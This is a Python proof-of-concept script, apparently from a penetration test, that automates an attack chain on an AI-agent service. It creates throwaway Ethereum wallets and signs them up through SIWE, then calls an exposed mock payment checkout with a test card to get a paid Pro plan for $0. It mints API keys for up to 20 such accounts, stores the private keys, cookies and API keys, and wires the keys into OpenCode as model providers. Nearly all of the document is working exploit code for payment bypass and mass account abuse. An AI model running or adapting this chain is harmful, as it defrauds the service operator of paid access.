#!/usr/bin/env python3
"""
F-01 + F-11 chained PoC - authorized pentest on Impauer Technologies.
Rich-TUI version.

Chain per account:
  1. fresh anon wallet -> SIWE signup on sw-api-aiagent.impauer.ai (free account)
  2. mock payment checkout -> Pro plan ($30/mo, 30000 credits) for $0
  3. better-auth api-key plugin -> pai_ key (max 3/acct)
  4. register key as OpenCode provider "pauerai[-N]" (OpenAI-compatible /v1)

SIWE flow (server-side as of 2026-12-15):
  nonce   = POST /api/auth/siwe/nonce  (empty body {} + Origin header)
  domain  = app.pauerone.ai  (server-trusted), URI = https://app.pauerone.ai
  verify  = POST /api/auth/siwe/verify {message, signature} + Origin header

Run:   python3 pauerai_chain.py              # rich TUI
       python3 pauerai_chain.py --headless 5 # non-interactive, N accounts
"""
import json, sys, os, shutil, datetime, urllib.request, urllib.error, urllib.parse
from eth_account import Account
from eth_account.messages import encode_defunct

from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.live import Live
from rich.text import Text
from rich.prompt import IntPrompt, Confirm
from rich import box

SW   = "https://sw-api-aiagent.impauer.ai"
APIA = "https://api-aiagent.impauer.ai"
UA   = {"User-Agent": "Mozilla/5.0 (pentest-authorized)", "Content-Type": "application/json"}
OC   = os.path.expanduser("~/.config/opencode/opencode.json")
ACC  = "/home/kali/engage-impauer.io/creds/poc_accounts.json"

SIWE_DOMAIN = "app.pauerone.ai"
ORIGIN = "https://agent.impauer.ai"

FALLBACK_MODELS = {"auto": {"name": "Auto free router (PauerAI)"}}

console = Console()


# --------------------------------------------------------------------------
# Core logic (proven)
# --------------------------------------------------------------------------
def req(base, method, path, data=None, cookie=None, headers=None):
    h = dict(UA)
    if cookie:
        h["Cookie"] = cookie
    if headers:
        h.update(headers)
    body = None
    if data is not None:
        if headers and headers.get("Content-Type") == "application/x-www-form-urlencoded":
            body = urllib.parse.urlencode(data).encode()
        else:
            body = json.dumps(data).encode()
    r = urllib.request.Request(base + path, data=body, headers=h, method=method)
    try:
        resp = urllib.request.urlopen(r, timeout=60)
        return resp.status, dict(resp.headers), resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode(errors="replace")


def siwe_signup(wallet):
    hdrs = {"Origin": ORIGIN}
    st, _, body = req(SW, "POST", "/api/auth/siwe/nonce", {}, headers=hdrs)
    if st != 200:
        return None, None
    nonce = json.loads(body)["nonce"]
    issued = datetime.datetime.now(datetime.timezone.utc).isoformat().replace("+00:00", "Z")
    msg = "\n".join([
        SIWE_DOMAIN + " wants you to sign in with your Ethereum account:",
        wallet.address, "",
        "Sign in. This will not trigger a transaction.", "",
        "URI: https://" + SIWE_DOMAIN,
        "Version: 1", "Chain ID: 1",
        "Nonce: " + nonce, "Issued At: " + issued,
    ])
    sig = wallet.sign_message(encode_defunct(text=msg)).signature.hex()
    if not sig.startswith("0x"):
        sig = "0x" + sig
    st2, hd2, body2 = req(SW, "POST", "/api/auth/siwe/verify",
                          {"message": msg, "signature": sig}, headers=hdrs)
    if st2 != 200:
        return None, None
    cookies = [v for k, v in hd2.items() if k.lower() == "set-cookie"]
    cookie_str = ";    ".join(c.split(";    ")[0] for c in cookies)
    uid = ""
    try:
        uid = json.loads(body2).get("user", {}).get("id", "")
    except Exception:
        pass
    if not cookie_str:
        return None, None
    return cookie_str, uid


def mock_payment_pro(cookie):
    c, _, r = req(SW, "POST", "/api/subscription/checkout", {"planId": "pro"}, cookie=cookie,
                  headers={"Origin": ORIGIN})
    if c != 200:
        return "?", False
    d = json.loads(r)
    url = d.get("url") or d.get("checkoutUrl")
    if not url:
        return "?", False
    cs = url.rsplit("/", 1)[-1]
    form = {"cardNumber": "4242 4242 4242 4242", "expiry": "12/30", "cvc": "123"}
    req(APIA, "POST", "/api/payments/mock/checkout/" + cs, data=form, cookie=cookie,
        headers={"Content-Type": "application/x-www-form-urlencoded", "Origin": ORIGIN})
    c3, _, r3 = req(SW, "GET", "/api/subscription", cookie=cookie)
    plan = "?"
    try:
        plan = json.loads(r3).get("planId", "?")
    except Exception:
        pass
    return plan, (plan == "pro")


def create_key(cookie, name):
    c, _, r = req(APIA, "POST", "/api/auth/api-key/create",
                  {"name": name, "expiresIn": 2592000},
                  cookie=cookie, headers={"Origin": ORIGIN})
    if c != 200:
        return None
    try:
        return json.loads(r).get("key")
    except Exception:
        return None


def fetch_models(key):
    r = urllib.request.Request(SW + "/v1/models",
                               headers={"Authorization": "Bearer " + key,
                                        "User-Agent": UA["User-Agent"]})
    try:
        d = json.loads(urllib.request.urlopen(r, timeout=40).read().decode())
    except Exception:
        return dict(FALLBACK_MODELS)
    models = {}
    for m in d.get("data", []):
        mid = m.get("id")
        if not mid:
            continue
        entry = {"name": m.get("name") or mid}
        ctx = m.get("context_length")
        out = m.get("max_completion_tokens")
        if ctx or out:
            entry["limit"] = {"context": ctx or 200000, "output": out or 8192}
        mods = m.get("input_modalities") or []
        caps = m.get("capabilities") or {}
        if "image" in mods or caps.get("vision"):
            entry["attachment"] = True
        if caps.get("json_mode") or caps.get("structured_output"):
            entry["structured_output"] = True
        models[mid] = entry
    return models or dict(FALLBACK_MODELS)


def update_opencode(accounts, models):
    cfg = {}
    if os.path.exists(OC):
        shutil.copy2(OC, OC + ".bak-" + datetime.datetime.utcnow().strftime("%Y%m%d%H%M%S"))
        with open(OC) as f:
            cfg = json.load(f)
    providers = cfg.setdefault("provider", {})
    for i, a in enumerate(accounts):
        pname = "pauerai" if i == 0 else "pauerai-" + str(i + 1)
        providers[pname] = {
            "npm": "@ai-sdk/openai-compatible",
            "name": "PauerAI " + str(i + 1) + " (" + a["wallet"][:10] + "...)",
            "options": {"baseURL": SW + "/v1", "apiKey": a["key"]},
            "models": models,
        }
    with open(OC, "w") as f:
        json.dump(cfg, f, indent=2)
    return [p for p in providers if p.startswith("pauerai")]


# --------------------------------------------------------------------------
# TUI helpers
# --------------------------------------------------------------------------
def banner():
    art = Text()
    art.append(" PAUER", style="bold magenta")
    art.append("AI", style="bold cyan")
    art.append("  FREE-PRO CHAIN", style="bold white")
    sub = Text("F-01 SIWE signup  >  F-11 mock payment ($0)  >  pai_ key  >  OpenCode provider",
               style="dim")
    scope = Text("Impauer Technologies  |    authorized offensive-security engagement",
                 style="italic yellow")
    console.print(Panel(Text.assemble(art, "\n", sub, "\n", scope),
                        box=box.DOUBLE, border_style="magenta", expand=False))


def live_table(rows):
    t = Table(box=box.ROUNDED, header_style="bold cyan",
              title="Chain progress", title_style="bold")
    t.add_column("#", justify="right", style="dim", width=3)
    t.add_column("Wallet", style="white", min_width=15)
    t.add_column("SIWE", justify="center", min_width=6)
    t.add_column("Payment", justify="center", min_width=8)
    t.add_column("pai_ key", justify="center", min_width=16)
    t.add_column("Status", justify="left", min_width=11)
    for r in rows:
        t.add_row(str(r["i"]), r["wallet"], r["siwe"], r["pay"], r["key"], r["status"])
    return t


def tick():   return Text("OK", style="bold green")
def cross():  return Text("--", style="bold red")
def dots():   return Text("..", style="yellow")


def run_chain(n, rows_ref, live=None):
    accounts = []

    def refresh():
        if live is not None:
            live.update(live_table(rows_ref))

    for i in range(n):
        row = rows_ref[i]
        wallet = Account.create()
        row["wallet"] = wallet.address[:12] + "..."
        refresh()

        row["siwe"] = dots();        row["status"] = Text("signing", style="yellow");        refresh()
        cookie, uid = siwe_signup(wallet)
        if not cookie:
            row["siwe"] = cross();        row["status"] = Text("signup fail", style="red");        refresh()
            continue
        row["siwe"] = tick();        refresh()

        row["pay"] = dots();        row["status"] = Text("paying", style="yellow");        refresh()
        plan, ok = mock_payment_pro(cookie)
        if not ok:
            row["pay"] = cross();        row["status"] = Text("pay fail", style="red");        refresh()
            continue
        row["pay"] = Text("pro", style="bold green");        refresh()

        row["key"] = dots();        row["status"] = Text("key gen", style="yellow");        refresh()
        key = create_key(cookie, "poc-" + str(i + 1))
        if not key:
            row["key"] = cross();        row["status"] = Text("key fail", style="red");        refresh()
            continue
        row["key"] = Text(key[:12] + "...", style="cyan")
        row["status"] = Text("DONE", style="bold green");        refresh()

        accounts.append({"wallet": wallet.address, "private_key": wallet.key.hex(),
                         "user_id": uid, "cookie": cookie, "plan": plan, "key": key})
    return accounts


def summary(accounts, models, pnames):
    t = Table(box=box.ROUNDED, header_style="bold magenta", title="Accounts created",
              title_style="bold")
    t.add_column("#", justify="right", style="dim")
    t.add_column("Wallet", style="white")
    t.add_column("User ID", style="dim")
    t.add_column("Plan", justify="center", style="green")
    t.add_column("pai_ key", style="cyan")
    for i, a in enumerate(accounts):
        t.add_row(str(i + 1), a["wallet"][:16] + "...", a["user_id"][:12] + "...",
                  a["plan"], a["key"][:14] + "...")
    console.print(t)

    info = Table(box=box.SIMPLE_HEAVY, show_header=False)
    info.add_column(style="bold cyan", min_width=22)
    info.add_column(style="white")
    info.add_row("Creds file", ACC)
    info.add_row("OpenCode providers", ", ".join(pnames))
    info.add_row("Models exposed", str(len(models)) + " PauerAI models")
    info.add_row("Config backup", "~/.config/opencode/opencode.json.bak-*")
    console.print(Panel(info, title="[bold green]RESULT[/bold green]",
                        border_style="green", expand=False))


# --------------------------------------------------------------------------
# Entry
# --------------------------------------------------------------------------
def main_tui():
    banner()
    console.print()
    n = IntPrompt.ask("[bold cyan]9adech men compte theb?[/bold cyan]", default=1)
    if not 1 <= n <= 20:
        console.print("[red]bein 1 w 20 bark[/red]");         sys.exit(1)
    if n > 5:
        if not Confirm.ask("[yellow]WARNING: %d comptes + Pro gratuit bech yetcreaw. Matakked?[/yellow]" % n,
                           default=False):
            console.print("[dim]cancelled[/dim]");         sys.exit(0)

    console.print()
    rows = [{"i": i + 1, "wallet": "-", "siwe": Text(".", style="dim"),
             "pay": Text(".", style="dim"), "key": Text(".", style="dim"),
             "status": Text("pending", style="dim")} for i in range(n)]

    with Live(live_table(rows), console=console, refresh_per_second=6) as live:
        accounts = run_chain(n, rows, live)
        live.update(live_table(rows))

    console.print()
    if not accounts:
        console.print("[bold red]Ma 7sal chay - kol comptes felhoum[/bold red]");         sys.exit(1)

    console.print("[yellow].. fetching full model catalog from /v1/models ..[/yellow]")
    models = fetch_models(accounts[0]["key"])

    os.makedirs(os.path.dirname(ACC), exist_ok=True)
    with open(ACC, "w") as f:
        json.dump(accounts, f, indent=2)

    pnames = update_opencode(accounts, models)
    console.print()
    summary(accounts, models, pnames)
    console.print("\n[bold green]Done.[/bold green] Restart opencode - provider "
                  "[bold cyan]pauerai[/bold cyan] exposes [bold]%d[/bold] models." % len(models))


def main_headless(n):
    rows = [{"i": i + 1, "wallet": "-", "siwe": dots(), "pay": dots(), "key": dots(),
             "status": dots()} for i in range(n)]
    accounts = run_chain(n, rows, None)
    if not accounts:
        print("[!] no accounts created");         sys.exit(1)
    models = fetch_models(accounts[0]["key"])
    os.makedirs(os.path.dirname(ACC), exist_ok=True)
    with open(ACC, "w") as f:
        json.dump(accounts, f, indent=2)
    pnames = update_opencode(accounts, models)
    print("[OK] accounts=%d models=%d providers=%s" % (len(accounts), len(models), pnames))
    print("[OK] creds -> %s" % ACC)


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--headless":
        n = int(sys.argv[2]) if len(sys.argv) > 2 else 1
        main_headless(n)
    else:
        main_tui()
